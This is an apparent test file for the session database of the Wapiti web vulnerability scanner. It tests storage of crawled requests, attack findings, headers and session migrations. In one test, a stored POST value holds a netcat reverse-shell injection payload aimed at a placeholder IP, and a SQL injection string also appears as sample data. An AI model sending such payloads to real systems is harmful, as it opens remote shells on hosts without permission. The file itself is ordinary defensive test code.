import asyncio
import os
import json
import random
import sqlite3
from pathlib import Path

import pytest
import httpx2
import respx2
from sqlalchemy import event, select, text
from sqlalchemy.sql.functions import count as sql_count

from wapitiCore.net.classes import CrawlerConfiguration
from wapitiCore.parsers.html_parser import Html
from wapitiCore.net import sql_persister
from wapitiCore.net.sql_persister import SqlPersister, HeadersType
from wapitiCore.net import Request
from wapitiCore.net.crawler import AsyncCrawler, Response


@pytest.mark.asyncio
@respx2.mock
async def test_persister_basic():
    url = "http://httpbin.org/?k=v"
    respx2.get(url).mock(return_value=httpx2.Response(200, text="Hello world!"))

    crawler_configuration = CrawlerConfiguration(Request("http://httpbin.org/"))
    async with AsyncCrawler.with_configuration(crawler_configuration) as crawler:
        try:
            os.unlink("/tmp/crawl.db")
        except FileNotFoundError:
            pass

        persister = SqlPersister("/tmp/crawl.db")
        await persister.create()
        await persister.set_root_url("http://httpbin.org/")

        simple_get = Request("http://httpbin.org/?k=v")

        simple_post = Request(
            "http://httpbin.org/post?var1=a&var2=b",
            post_params=[["post1", "c"], ["post2", "d"]]
        )
        await persister.set_to_browse([simple_get, simple_post])

        assert await persister.get_root_url() == "http://httpbin.org/"
        assert await persister.count_paths() == 2
        assert not [__ async for __ in persister.get_links()]
        assert not [__ async for __ in persister.get_forms()]
        assert not [__ async for __ in persister.get_payloads()]

        stored_requests = {__ async for __ in persister.get_to_browse()}
        assert simple_get in stored_requests
        assert simple_post in stored_requests

        # If there is some requests stored then it means scan was started
        assert await persister.has_scan_started()
        assert not await persister.has_scan_finished()
        assert not await persister.have_attacks_started()

        for req in stored_requests:
            if req == simple_get:
                response = await crawler.async_send(req)
                # Add the sent request
                await persister.save_request(req, response)
                assert req.path_id == 1
                assert await persister.get_path_by_id(1) == req
                break

        # Should be one now as the link was crawled
        assert len([__ async for __ in persister.get_links()]) == 1
        # We still have two entries in paths though as the resource just got updated
        assert await persister.count_paths() == 2

        await persister.set_attacked([1], "xss")
        assert await persister.count_attacked("xss") == 1
        assert await persister.have_attacks_started()

        naughty_get = Request("http://httpbin.org/?k=1%20%OR%200")

        await persister.add_payload(
            "vulnerability",  # payload_type
            "sql",  # module
            "SQL Injection",  # category
            1,  # level
            naughty_get,  # request
            "k",  # parameter
            "OR bypass"  # info
        )

        assert [__ async for __ in persister.get_payloads()]
        await persister.flush_attacks()
        assert not await persister.have_attacks_started()
        assert not [__ async for __ in persister.get_payloads()]
        await persister.flush_session()
        assert not await persister.count_paths()

        naughty_post = Request(
            "http://httpbin.org/post?var1=a&var2=b",
            post_params=[["post1", "c"], ["post2", ";nc -e /bin/bash 9.9.9.9 9999"]]
        )

        await persister.add_payload(
            "vulnerability",  # payload_type
            "exec",  # module
            "Command Execution",  # category
            1,  # level
            naughty_post,  # request
            "post2",  # parameter
            ";nc -e /bin/bash 9.9.9.9 9999"  # info
        )
        payload = [__ async for __ in persister.get_payloads()][0]
        await persister.close()
        assert naughty_post == payload.evil_request
        assert payload.parameter == "post2"


@pytest.mark.asyncio
@respx2.mock
async def test_persister_upload():
    try:
        os.unlink("/tmp/crawl.db")
    except FileNotFoundError:
        pass

    persister = SqlPersister("/tmp/crawl.db")
    await persister.create()
    await persister.set_root_url("http://httpbin.org/")

    simple_upload = Request(
        "http://httpbin.org/post?qs1",
        post_params=[["post1", "c"], ["post2", "d"]],
        file_params=[["file1", ("'fname1", b"content", "text/plain")], ["file2", ("fname2", b"content", "text/plain")]]
    )

    xml_upload = Request(
        "http://httpbin.org/post?qs1",
        post_params=[["post1", "c"], ["post2", "d"]],
        file_params=[["calendar", ("calendar.xml", b"<xml>Hello there</xml>", "application/xml")]]
    )
    await persister.save_request(simple_upload)
    await persister.save_request(xml_upload)
    assert await persister.count_paths() == 2
    stored_requests = {__ async for __ in persister.get_to_browse()}
    assert simple_upload in stored_requests
    assert xml_upload in stored_requests

    respx2.post("http://httpbin.org/post?qs1").mock(return_value=httpx2.Response(200, text="Hello there"))
    crawler_configuration = CrawlerConfiguration(Request("http://httpbin.org/"))
    async with AsyncCrawler.with_configuration(crawler_configuration) as crawler:
        for req in stored_requests:
            response = await crawler.async_send(req)
            await persister.save_request(req, response)

            if req == simple_upload:
                assert req.file_params == simple_upload.file_params
                assert req.file_params[0] == ["file1", ("'fname1", b"content", "text/plain")]
                assert req.file_params[1] == ["file2", ("fname2", b"content", "text/plain")]
            else:
                assert req.file_params == xml_upload.file_params
                assert req.file_params[0] == [
                    "calendar", ("calendar.xml", b"<xml>Hello there</xml>", "application/xml")
                ]

        naughty_file = Request(
            "http://httpbin.org/post?qs1",
            post_params=[["post1", "c"], ["post2", "d"]],
            file_params=[["calendar", ("calendar.xml", b"<xml>XXE there</xml>", "application/xml")]]
        )

        await persister.add_payload(
            "vulnerability",  # payload_type
            "exec",  # module
            "Command Execution",  # category
            1,  # level
            naughty_file,  # request
            "calendar",  # parameter
            "<xml>XXE there</xml>"  # info
        )
        payload = [__ async for __ in persister.get_payloads()][0]
        assert naughty_file == payload.evil_request
        assert payload.parameter == "calendar"
        assert len([__ async for __ in persister.get_forms(path="http://httpbin.org/post")]) == 2


@pytest.mark.asyncio
@respx2.mock
async def test_persister_forms():
    fixture = Path(__file__).parent / "data" / "forms.html"
    with fixture.open() as data_body:
        url = "http://perdu.com/"
        respx2.get(url).mock(return_value=httpx2.Response(200, text=data_body.read()))

        resp = httpx2.get(url, follow_redirects=False)
        page = Html(Response(resp).content, url)

        requests = []
        for form in page.iter_forms():
            for request in form.to_requests():
                requests.append(request)

        try:
            os.unlink("/tmp/crawl.db")
        except FileNotFoundError:
            pass

        persister = SqlPersister("/tmp/crawl.db")
        await persister.create()
        await persister.set_root_url("http://httpbin.org/")
        await persister.set_to_browse(requests)

        # 8 forms but one with a formaction button
        assert await persister.count_paths() == 9

        extracted_forms = [__ async for __ in persister.get_to_browse()]
        assert len(extracted_forms) == 9
        assert set(requests) == set(extracted_forms)

        for form in extracted_forms:
            if form.file_path == "/upload.php":
                assert form.file_params[0] == ["file", ("pix.gif", b"GIF89a", "image/gif")]
            elif form.file_path == "/fields.php":
                assert ["file", "pix.gif"] in form.post_params


@pytest.mark.asyncio
async def test_raw_post():
    json_req = Request(
        "http://httpbin.org/post?a=b",
        post_params=json.dumps({"z": 1, "a": 2}),
        enctype="application/json"
    )

    try:
        os.unlink("/tmp/crawl.db")
    except FileNotFoundError:
        pass

    persister = SqlPersister("/tmp/crawl.db")
    await persister.create()
    await persister.set_root_url("http://httpbin.org/")
    await persister.set_to_browse([json_req])
    assert await persister.count_paths() == 1

    extracted = [__ async for __ in persister.get_to_browse()][0]
    assert json_req == extracted
    assert json.loads(extracted.post_params) == {"z": 1, "a": 2}

    naughty_json = Request(
        "http://httpbin.org/post?a=b",
        post_params=json.dumps({"z": "I'm a naughty value", "a": 2}),
        enctype="application/json"
    )
    await persister.add_payload(
        "vulnerability",  # payload_type
        "exec",  # module
        "Command Execution",  # category
        1,  # level
        naughty_json,  # request
        "z",  # parameter
        "I'm a naughty value"  # info
    )
    payload = [__ async for __ in persister.get_payloads()][0]
    assert naughty_json == payload.evil_request
    assert payload.parameter == "z"


@pytest.mark.asyncio
async def test_suppressed_findings_derived_from_passive_state():
    try:
        os.unlink("/tmp/suppressed.db")
    except FileNotFoundError:
        pass

    persister = SqlPersister("/tmp/suppressed.db")
    await persister.create()

    # No passive state stored yet -> nothing suppressed
    assert await persister.get_suppressed_findings() == {}

    # The report's per-category totals are aggregated across every module's own
    # suppressed_by_category, all read from the single persisted passive state.
    await persister.set_passive_scanner_state({
        "csp": {"suppressed_by_category": {"Content Security Policy Configuration": 5, "HSTS": 1}},
        "https_redirect": {"suppressed_by_category": {"HSTS": 1}},
        "cookie_flags": {"occurrences": {"x": 1}},  # no suppressions -> contributes nothing
    })
    assert await persister.get_suppressed_findings() == {
        "Content Security Policy Configuration": 5,
        "HSTS": 2,
    }

    await persister.close()


@pytest.mark.asyncio
async def test_passive_scanner_state_round_trip():
    try:
        os.unlink("/tmp/passive_state.db")
    except FileNotFoundError:
        pass

    persister = SqlPersister("/tmp/passive_state.db")
    await persister.create()

    # No state stored yet
    assert await persister.get_passive_scanner_state() == {}

    # Mirrors PassiveModule.get_state: occurrences is a list of [key, count] pairs,
    # and composite keys are lists (JSON has no tuple) — this must survive the blob.
    state = {
        "csp": {"occurrences": [[["example.com", "CSP", "Missing"], 1]], "suppressed_findings": 2,
                "suppressed_by_category": {"CSP": 2}},
        "https_redirect": {"occurrences": [["example.com", 1]], "suppressed_findings": 0,
                            "suppressed_by_category": {}},
    }
    await persister.set_passive_scanner_state(state)
    assert await persister.get_passive_scanner_state() == state

    # Writing again overwrites the previous value (upsert on the key)
    await persister.set_passive_scanner_state({"csp": {"occurrences": {"c": 1}}})
    assert await persister.get_passive_scanner_state() == {"csp": {"occurrences": {"c": 1}}}

    await persister.close()


@pytest.mark.asyncio
async def test_flush_attacks_forgets_passive_scanner_state(tmp_path):
    """Passive findings are deleted along with the payloads: their deduplication keys must go too,
    or attacking again would count the same findings as suppressed instead of reporting them."""
    persister = SqlPersister(str(tmp_path / "flush.db"))
    await persister.create()
    await persister.set_passive_scanner_state({
        "stacktrace_disclosure": {"occurrences": [[[".NET", "SqlException"], 1]]}
    })

    await persister.flush_attacks()

    assert await persister.get_passive_scanner_state() == {}
    await persister.close()


@pytest.mark.asyncio
async def test_headers_round_trip_keeps_duplicates_and_case_insensitivity(tmp_path):
    persister = SqlPersister(str(tmp_path / "crawl.db"))
    await persister.create()
    await persister.set_root_url("http://perdu.com/")

    request = Request("http://perdu.com/?k=v")
    request.set_sent_headers(httpx2.Headers([("X-Custom", "sent")]))
    response = Response(
        httpx2.Response(
            200,
            headers=[("Set-Cookie", "a=1"), ("Set-Cookie", "b=2"), ("Content-Type", "text/html")],
            text="Hello"
        ),
        "http://perdu.com/?k=v"
    )
    await persister.save_request(request, response)

    links = [__ async for __ in persister.get_links()]
    assert len(links) == 1
    stored_request, stored_response = links[0]
    assert stored_request.headers["x-custom"] == "sent"
    assert stored_response.headers["content-type"] == "text/html"

    # The column itself keeps duplicate headers
    async with persister._engine.begin() as conn:
        row = (await conn.execute(select(persister.responses.c.headers))).fetchone()
    assert isinstance(row.headers, httpx2.Headers)
    assert row.headers.get_list("set-cookie") == ["a=1", "b=2"]
    await persister.close()


@pytest.mark.asyncio
async def test_non_ascii_headers_round_trip_byte_for_byte(tmp_path):
    persister = SqlPersister(str(tmp_path / "crawl.db"))
    await persister.create()
    await persister.set_root_url("http://perdu.com/")

    raw_response_headers = [
        (b"Location", b"/caf\xe9"),  # latin-1
        (b"Content-Disposition", b"attachment; filename=\"\xc3\xa9t\xc3\xa9.txt\""),  # UTF-8
        (b"X-Broken", b"\xff\x00\x80"),  # not valid in any text encoding
        (b"Set-Cookie", b"a=1"),
        (b"Set-Cookie", b"b=2"),
    ]
    request = Request("http://perdu.com/?k=v")
    request.set_sent_headers(httpx2.Headers([(b"X-Sent", b"caf\xe9")]))
    response = Response(httpx2.Response(200, headers=raw_response_headers, text="Hello"), "http://perdu.com/?k=v")
    await persister.save_request(request, response)

    async with persister._engine.begin() as conn:
        row = (await conn.execute(select(persister.responses.c.headers))).fetchone()
    # httpx2 appends Content-Length and Content-Type for the text body
    assert row.headers.raw[:len(raw_response_headers)] == raw_response_headers
    assert row.headers["location"] == "/caf\xe9"

    links = [__ async for __ in persister.get_links()]
    assert len(links) == 1
    stored_request, stored_response = links[0]
    assert stored_request.headers.raw == [(b"X-Sent", b"caf\xe9")]
    assert stored_response.headers.get_list("set-cookie") == ["a=1", "b=2"]
    await persister.close()


def test_headers_type_reads_legacy_json_list():
    # Format written by Wapiti 3.3.3 to 3.3.5: decoded strings, lowercase names
    legacy = json.dumps(
        [["content-type", "text/html"], ["location", "/été"], ["set-cookie", "a=1"], ["set-cookie", "b=2"]]
    )
    headers = HeadersType().process_result_value(legacy, None)
    assert isinstance(headers, httpx2.Headers)
    assert headers["content-type"] == "text/html"
    assert headers.get_list("set-cookie") == ["a=1", "b=2"]
    assert headers.raw[1] == (b"location", "/été".encode("utf-8"))


def test_headers_type_stores_ascii_json():
    stored = HeadersType().process_bind_param(httpx2.Headers([(b"Location", b"/caf\xe9\x00")]), None)
    stored.encode("ascii")  # must not raise: portable to any database
    assert HeadersType().process_result_value(stored, None).raw == [(b"Location", b"/caf\xe9\x00")]


@pytest.mark.asyncio
async def test_session_without_format_marker_is_rejected(tmp_path):
    from wapitiCore.net.sql_persister import IncompatibleSessionError, SESSION_FORMAT_KEY

    db_file = tmp_path / "crawl.db"
    persister = SqlPersister(str(db_file))
    await persister.create()
    # Simulate a session created by a version predating the format marker
    async with persister._engine.begin() as conn:
        await conn.execute(persister.scan_infos.delete().where(persister.scan_infos.c.key == SESSION_FORMAT_KEY))
    await persister.close()

    with pytest.raises(IncompatibleSessionError):
        await SqlPersister(str(db_file)).create()

    # A session with the current marker opens fine
    persister = SqlPersister(str(db_file))
    async with persister._engine.begin() as conn:
        await conn.execute(
            persister.scan_infos.insert().values(key=SESSION_FORMAT_KEY, value=str(sql_persister.SESSION_FORMAT))
        )
    await persister.create()
    await persister.close()


async def _session_with_two_requests(db_file) -> SqlPersister:
    persister = SqlPersister(str(db_file))
    await persister.create()
    await persister.set_root_url("http://perdu.com/")
    for url in ("http://perdu.com/keep?a=1", "http://perdu.com/drop?b=2"):
        request = Request(url)
        await persister.save_request(request, Response(httpx2.Response(200, text="OK"), url))
    await persister.close()
    return persister


async def _paths_and_format(db_file):
    persister = SqlPersister(str(db_file))
    paths = [request.path async for request, _ in persister.get_links()]
    session_format = await persister._get_session_format()
    await persister.close()
    return paths, session_format


@pytest.mark.asyncio
async def test_old_session_is_migrated_step_by_step_and_drops_what_it_cannot_convert(tmp_path, monkeypatch):
    db_file = tmp_path / "crawl.db"
    await _session_with_two_requests(db_file)

    # The session was just written in the current format: pretend two newer formats exist
    current = sql_persister.SESSION_FORMAT
    calls = []

    async def first_step(persister, conn):
        calls.append(current)
        # Pretend the second request can't be converted
        result = await conn.execute(select(persister.paths.c.path_id).where(persister.paths.c.path.endswith("/drop")))
        await persister.delete_paths(conn, [row.path_id for row in result.fetchall()])
        return 1

    async def second_step(persister, conn):
        calls.append(current + 1)
        await conn.execute(persister.scan_infos.insert().values(key="migrated", value="yes"))
        return 0

    monkeypatch.setattr(sql_persister, "SESSION_FORMAT", current + 2)
    monkeypatch.setitem(sql_persister.SESSION_MIGRATIONS, current, first_step)
    monkeypatch.setitem(sql_persister.SESSION_MIGRATIONS, current + 1, second_step)

    persister = SqlPersister(str(db_file))
    await persister.create()
    await persister.close()

    assert calls == [current, current + 1]
    assert await _paths_and_format(db_file) == (["http://perdu.com/keep"], current + 2)

    # Already migrated: nothing runs again
    calls.clear()
    persister = SqlPersister(str(db_file))
    await persister.create()
    await persister.close()
    assert not calls


@pytest.mark.asyncio
async def test_failed_migration_leaves_the_session_untouched(tmp_path, monkeypatch):
    db_file = tmp_path / "crawl.db"
    await _session_with_two_requests(db_file)

    async def broken(persister, conn):
        await persister.delete_paths(conn, [1, 2])
        raise ValueError("boom")

    current = sql_persister.SESSION_FORMAT
    monkeypatch.setattr(sql_persister, "SESSION_FORMAT", current + 1)
    monkeypatch.setitem(sql_persister.SESSION_MIGRATIONS, current, broken)

    with pytest.raises(sql_persister.IncompatibleSessionError, match="boom"):
        await SqlPersister(str(db_file)).create()

    paths, session_format = await _paths_and_format(db_file)
    assert sorted(paths) == ["http://perdu.com/drop", "http://perdu.com/keep"]
    assert session_format == current


@pytest.mark.asyncio
async def test_session_without_migration_path_or_from_newer_version_is_rejected(tmp_path, monkeypatch):
    db_file = tmp_path / "crawl.db"
    await _session_with_two_requests(db_file)

    # No migration registered from the format of the session
    current = sql_persister.SESSION_FORMAT
    monkeypatch.setattr(sql_persister, "SESSION_FORMAT", current + 1)
    with pytest.raises(sql_persister.IncompatibleSessionError):
        await SqlPersister(str(db_file)).create()
    assert (await _paths_and_format(db_file))[1] == current

    # Session written by a newer Wapiti
    monkeypatch.setattr(sql_persister, "SESSION_FORMAT", current - 1)
    with pytest.raises(sql_persister.IncompatibleSessionError):
        await SqlPersister(str(db_file)).create()


@pytest.mark.asyncio
async def test_format_2_session_gets_the_query_column_and_keeps_its_requests(tmp_path):
    db_file = tmp_path / "crawl.db"
    persister = SqlPersister(str(db_file))
    await persister.create()
    await persister.set_root_url("http://perdu.com/")
    url = "http://perdu.com/a?q=a%20b&flag"
    request = Request("http://perdu.com/a", get_params=[["q", "a b"], ["flag", None]])
    await persister.save_request(request, Response(httpx2.Response(200, text="OK"), url))
    # Turn the session into what format 2 wrote: no query column, the parameters are only in the params table
    async with persister._engine.begin() as conn:  # pylint: disable=protected-access
        await conn.execute(text(f"ALTER TABLE {persister.paths.name} DROP COLUMN query"))
        await conn.execute(text(f"ALTER TABLE {persister.paths.name} DROP COLUMN body"))
        await conn.execute(
            persister.scan_infos.update().where(
                persister.scan_infos.c.key == sql_persister.SESSION_FORMAT_KEY
            ).values(value="2")
        )
    await persister.close()

    persister = SqlPersister(str(db_file))
    await persister.create()
    # pylint: disable-next=protected-access
    assert await persister._get_session_format() == sql_persister.SESSION_FORMAT

    reloaded = [request async for request, _ in persister.get_links()]
    assert [request.url for request in reloaded] == [url]
    assert reloaded[0].get_params == [["q", "a b"], ["flag", None]]

    # A request saved after the migration uses the new column, next to the converted one
    await persister.save_request(Request("http://perdu.com/b?x=a+b&&y=%ZZ"), None)
    to_browse = [request async for request in persister.get_to_browse()]
    assert [request.url for request in to_browse] == ["http://perdu.com/b?x=a+b&&y=%ZZ"]
    await persister.close()


@pytest.mark.asyncio
async def test_format_3_session_gets_the_body_column_and_keeps_its_requests(tmp_path):
    db_file = tmp_path / "crawl.db"
    persister = SqlPersister(str(db_file))
    await persister.create()
    await persister.set_root_url("http://perdu.com/")
    form = Request("http://perdu.com/form", method="POST", post_params=[["q", "a b"], ["flag", None]])
    api = Request("http://perdu.com/api", method="POST", post_params='{"a": 1}', enctype="application/json")
    for request in (form, api):
        await persister.save_request(request, Response(httpx2.Response(200, text="OK"), request.url))
    # Turn the session into what format 3 wrote: no body column, a raw body is a single marked row of params
    async with persister._engine.begin() as conn:  # pylint: disable=protected-access
        await conn.execute(text(f"ALTER TABLE {persister.paths.name} DROP COLUMN body"))
        await conn.execute(
            persister.params.insert().values(
                path_id=2, type="POST", position=0, name=sql_persister.RAW_BODY_PARAM, value1='{"a": 1}'
            )
        )
        await conn.execute(
            persister.scan_infos.update().where(
                persister.scan_infos.c.key == sql_persister.SESSION_FORMAT_KEY
            ).values(value="3")
        )
    await persister.close()

    persister = SqlPersister(str(db_file))
    await persister.create()
    # pylint: disable-next=protected-access
    assert await persister._get_session_format() == sql_persister.SESSION_FORMAT

    reloaded = {request.path: request async for request, _ in persister.get_forms()}
    assert reloaded["http://perdu.com/form"].post_params == [["q", "a b"], ["flag", None]]
    assert reloaded["http://perdu.com/form"].body == "q=a+b&flag"
    assert reloaded["http://perdu.com/api"].post_params == '{"a": 1}'
    assert reloaded["http://perdu.com/api"] == api

    # A request saved after the migration uses the new column, next to the converted ones
    await persister.save_request(Request("http://perdu.com/b", method="POST", post_params="x=a+b&&y=%ZZ"), None)
    to_browse = [request async for request in persister.get_to_browse()]
    assert [request.body for request in to_browse] == ["x=a+b&&y=%ZZ"]
    assert to_browse[0].post_params == [["x", "a b"], ["y", "%ZZ"]]
    await persister.close()


@pytest.mark.asyncio
async def test_file_content_is_stored_as_bytes(tmp_path):
    persister = SqlPersister(str(tmp_path / "crawl.db"))
    await persister.create()
    await persister.set_root_url("http://perdu.com/")
    request = Request(
        "http://perdu.com/upload",
        method="POST",
        file_params=[["doc", ("a.txt", "caf\u00e9", "text/plain")], ["pix", ("a.bin", b"\x00\xff")]],
    )
    await persister.save_request(request, Response(httpx2.Response(200, text="OK"), request.url))

    async with persister._engine.begin() as conn:  # pylint: disable=protected-access
        result = await conn.execute(text(f"SELECT typeof(value2) FROM {persister.params.name} ORDER BY position"))
        assert [row[0] for row in result.fetchall()] == ["blob", "blob"]

    reloaded = [request async for request, _ in persister.get_forms()][0]
    # A content given as text comes back as the bytes that are sent
    assert reloaded.file_params == [
        ["doc", ("a.txt", "caf\u00e9".encode(), "text/plain")], ["pix", ("a.bin", b"\x00\xff")]
    ]
    await persister.close()


@pytest.mark.asyncio
async def test_format_4_session_gets_its_file_contents_as_bytes(tmp_path):
    db_file = tmp_path / "crawl.db"
    persister = SqlPersister(str(db_file))
    await persister.create()
    await persister.set_root_url("http://perdu.com/")
    request = Request(
        "http://perdu.com/upload",
        method="POST",
        file_params=[["doc", ("a.txt", b"placeholder", "text/plain")], ["pix", ("a.bin", b"\x00\xff")]],
    )
    await persister.save_request(request, Response(httpx2.Response(200, text="OK"), request.url))
    # Turn the session into what format 4 wrote for a content given as text: text in the column
    async with persister._engine.begin() as conn:  # pylint: disable=protected-access
        await conn.execute(
            text(f"UPDATE {persister.params.name} SET value2 = 'caf\u00e9' WHERE name = 'doc'")
        )
        await conn.execute(
            persister.scan_infos.update().where(
                persister.scan_infos.c.key == sql_persister.SESSION_FORMAT_KEY
            ).values(value="4")
        )
    await persister.close()

    persister = SqlPersister(str(db_file))
    await persister.create()
    # pylint: disable-next=protected-access
    assert await persister._get_session_format() == sql_persister.SESSION_FORMAT

    reloaded = [request async for request, _ in persister.get_forms()][0]
    assert reloaded.file_params == [
        ["doc", ("a.txt", "caf\u00e9".encode(), "text/plain")], ["pix", ("a.bin", b"\x00\xff")]
    ]
    await persister.close()


NASTY_STRINGS = [
    "",
    "plain ASCII with spaces and punctuation: /?&=;'\"<>#",
    "100% sure, %41 is not decoded and %25 stays %25",
    "caf\u00e9 \u65e5\u672c\u8a9e \U0001f600",
    "nul\x00 tab\t cr\r lf\n del\x7f",
    "lone surrogates \udce9 \ud800 and a pair written apart \ud83d\ude00",
    "\ufffd\ufffe\uffff",
]


def _is_sendable(value: str) -> bool:
    try:
        value.encode("utf-8")
    except UnicodeEncodeError:
        return False
    return True


def test_encoded_text_is_printable_ascii_and_lossless():
    alphabet = ["a", "%", " ", "\x00", "\n", "\x7f", "\u00e9", "\u65e5", "\U0001f600", "\udce9", "\ud800", "%25", "%E9"]
    generator = random.Random(1)
    samples = NASTY_STRINGS + [
        "".join(generator.choice(alphabet) for _ in range(generator.randint(0, 12))) for _ in range(5000)
    ]
    for sample in samples:
        encoded = sql_persister.encode_text(sample)
        assert encoded.isascii() and encoded.isprintable(), repr(sample)
        assert sql_persister.decode_text(encoded) == sample, repr(sample)
        # Never encoded twice by mistake: the encoded form of a plain value is the value itself
        if sample.isascii() and sample.isprintable() and "%" not in sample:
            assert encoded == sample


@pytest.mark.asyncio
async def test_free_text_survives_the_session_database(tmp_path):
    persister = SqlPersister(str(tmp_path / "crawl.db"))
    await persister.create()
    # Not what the HTTP library would accept on the wire, but nothing must be lost or refused by the storage
    for index, nasty in enumerate(NASTY_STRINGS):
        # A lone surrogate can't be sent, so it can't be a parameter: it may still come in a referer, a response
        # URL or the description of a finding
        sendable = nasty if _is_sendable(nasty) else "x"
        request = Request(
            f"http://perdu.com/{index}",
            method="POST",
            get_params=[[sendable, sendable]],
            post_params=[[sendable, sendable]],
            file_params=[[sendable, (sendable, b"content")]],
            referer=nasty,
        )
        # (a response always has a URL)
        response = Response(httpx2.Response(200, text="OK"), nasty or "-")
        await persister.save_request(request, response)
        await persister.add_payload("vulnerability", "mod_test", "Test", 1, request, nasty, nasty, [], response)

    async with persister._engine.begin() as conn:  # pylint: disable=protected-access
        for table, column in (
                (persister.paths, "referer"), (persister.params, "name"), (persister.params, "value1"),
                (persister.payloads, "parameter"), (persister.payloads, "info"), (persister.responses, "url"),
        ):
            result = await conn.execute(text(f"SELECT {column} FROM {table.name}"))
            for (stored,) in result.fetchall():
                assert stored.isascii() and stored.isprintable(), (table.name, column, stored)

    payloads = [payload async for payload in persister.get_payloads()]
    assert [payload.parameter for payload in payloads] == NASTY_STRINGS
    assert [payload.info for payload in payloads] == NASTY_STRINGS
    assert [payload.response.url for payload in payloads] == ["-"] + NASTY_STRINGS[1:]
    for nasty, payload in zip(NASTY_STRINGS, payloads):
        evil = payload.evil_request
        sendable = nasty if _is_sendable(nasty) else "x"
        assert evil.referer == nasty
        assert evil.get_params == [[sendable, sendable]]
        assert evil.post_params == [[sendable, sendable]]
        assert evil.file_params == [[sendable, (sendable, b"content")]]

    # A value compared with an encoded column is encoded the same way
    await persister.set_root_url(NASTY_STRINGS[4])
    assert await persister.get_root_url() == NASTY_STRINGS[4]
    await persister.save_request(Request("http://perdu.com/100% caf\u00e9"), Response(httpx2.Response(200), "u"))
    found = [request.path async for request, _ in persister.get_links(path="http://perdu.com/100% caf\u00e9")]
    assert found == ["http://perdu.com/100% caf\u00e9"]
    await persister.close()


@pytest.mark.asyncio
async def test_format_5_session_gets_its_free_text_encoded(tmp_path):
    db_file = tmp_path / "crawl.db"
    persister = SqlPersister(str(db_file))
    await persister.create()
    await persister.set_root_url("http://perdu.com/")
    plain = Request("http://perdu.com/plain", get_params=[["a", "b"]], referer="http://perdu.com/")
    nasty = Request("http://perdu.com/nasty", method="POST", post_params=[["n", "v"]], enctype="text/plain")
    for request in (plain, nasty):
        await persister.save_request(request, Response(httpx2.Response(200, text="OK"), request.url))
    await persister.add_payload("vulnerability", "mod_test", "Test", 1, nasty, "n", "info", [], None)
    # Turn the session into what format 5 wrote: the values as they are, percent signs and NUL included
    async with persister._engine.begin() as conn:  # pylint: disable=protected-access
        for statement, value in (
                (
                    f"UPDATE {persister.paths.name} SET path = :v, referer = :v WHERE path LIKE '%nasty'",
                    "http://perdu.com/100% caf\u00e9",
                ),
                (
                    f"UPDATE {persister.params.name} SET name = :v, value1 = :v WHERE name = 'n'",
                    "a%20b\x00\U0001f600",
                ),
                (f"UPDATE {persister.payloads.name} SET parameter = :v, info = :v", "50% of <b>\u00e9</b>"),
                (
                    f"UPDATE {persister.scan_infos.name} SET value = :v WHERE key = 'root_url'",
                    "http://perdu.com/caf\u00e9%41",
                ),
        ):
            await conn.execute(text(statement), {"v": value})
        await conn.execute(
            persister.scan_infos.update().where(
                persister.scan_infos.c.key == sql_persister.SESSION_FORMAT_KEY
            ).values(value="5")
        )
    await persister.close()

    persister = SqlPersister(str(db_file))
    await persister.create()
    # pylint: disable-next=protected-access
    assert await persister._get_session_format() == sql_persister.SESSION_FORMAT
    assert await persister.get_root_url() == "http://perdu.com/caf\u00e9%41"

    links = [request async for request, _ in persister.get_links()]
    assert [(request.path, request.get_params, request.referer) for request in links] == [
        ("http://perdu.com/plain", [["a", "b"]], "http://perdu.com/")
    ]
    forms = [request async for request, _ in persister.get_forms()]
    assert [(request.path, request.referer) for request in forms] == [
        ("http://perdu.com/100% caf\u00e9", "http://perdu.com/100% caf\u00e9")
    ]
    assert forms[0].post_params == [["a%20b\x00\U0001f600", "a%20b\x00\U0001f600"]]

    payloads = [payload async for payload in persister.get_payloads()]
    assert [(payload.parameter, payload.info) for payload in payloads] == [("50% of <b>\u00e9</b>",) * 2]
    await persister.close()


@pytest.mark.asyncio
async def test_flush_respects_foreign_keys_and_leaves_no_orphan(tmp_path):
    persister = SqlPersister(str(tmp_path / "crawl.db"))

    # SQLite does not enforce foreign keys unless asked: do it, like the other databases
    @event.listens_for(persister._engine.sync_engine, "connect")  # pylint: disable=protected-access
    def enforce_foreign_keys(dbapi_connection, _connection_record):
        dbapi_connection.execute("PRAGMA foreign_keys=ON")

    async def count(table) -> int:
        async with persister._engine.begin() as conn:  # pylint: disable=protected-access
            return (await conn.execute(select(sql_count()).select_from(table))).scalar()

    await persister.create()
    await persister.set_root_url("http://perdu.com/")
    crawled = Request("http://perdu.com/form?a=b", method="POST", post_params=[["c", "d"]])
    await persister.save_request(crawled, Response(httpx2.Response(200, text="OK"), crawled.url))
    crawled = [request async for request, _ in persister.get_forms()][0]
    evil = Request("http://perdu.com/form?a=evil", method="POST", post_params=[["c", "d"]])
    await persister.add_payload(
        "vulnerability", "mod_test", "Test", 1, evil, "a", "info", [], Response(httpx2.Response(500), evil.url)
    )
    await persister.set_attacked([crawled.path_id], "mod_test")
    assert await count(persister.responses) == 2

    await persister.flush_attacks()
    # The crawled request and its response are kept, everything about the attack is gone
    assert [request.url async for request, _ in persister.get_forms()] == [crawled.url]
    assert await count(persister.params) == 2
    assert await count(persister.responses) == 1
    assert await count(persister.payloads) == 0
    assert await count(persister.attack_logs) == 0

    await persister.add_payload(
        "vulnerability", "mod_test", "Test", 1, evil, "a", "info", [], Response(httpx2.Response(500), evil.url)
    )
    await persister.flush_session()
    for table in (persister.paths, persister.params, persister.payloads, persister.attack_logs, persister.responses):
        assert await count(table) == 0, table.name
    assert await persister.get_root_url() == "http://perdu.com/"
    await persister.close()


@pytest.mark.asyncio
async def test_method_and_content_types_have_no_limit(tmp_path):
    persister = SqlPersister(str(tmp_path / "crawl.db"))
    await persister.create()
    # What a browser or a target may give: longer than the old limits, with characters a strict database refuses
    method = "VERYLONGCUSTOMMETHODé"
    enctype = "multipart/form-data; boundary=" + "x" * 300 + "%00\x00"
    mime = "image/" + "y" * 300 + "é"
    request = Request(
        "http://perdu.com/up",
        method="POST",
        post_params=[["a", "b"]],
        file_params=[["f", ("a.bin", b"\x00", mime)]],
        enctype=enctype,
        encoding="x-user-definedé",
    )
    await persister.save_request(request, Response(httpx2.Response(200, text="OK"), request.url))
    odd = Request("http://perdu.com/odd", method=method)
    await persister.save_request(odd, Response(httpx2.Response(200, text="OK"), odd.url))

    reloaded = [request async for request, _ in persister.get_forms()][0]
    assert reloaded.enctype == enctype
    assert reloaded.encoding == "x-user-definedé"
    assert reloaded.file_params == [["f", ("a.bin", b"\x00", mime)]]
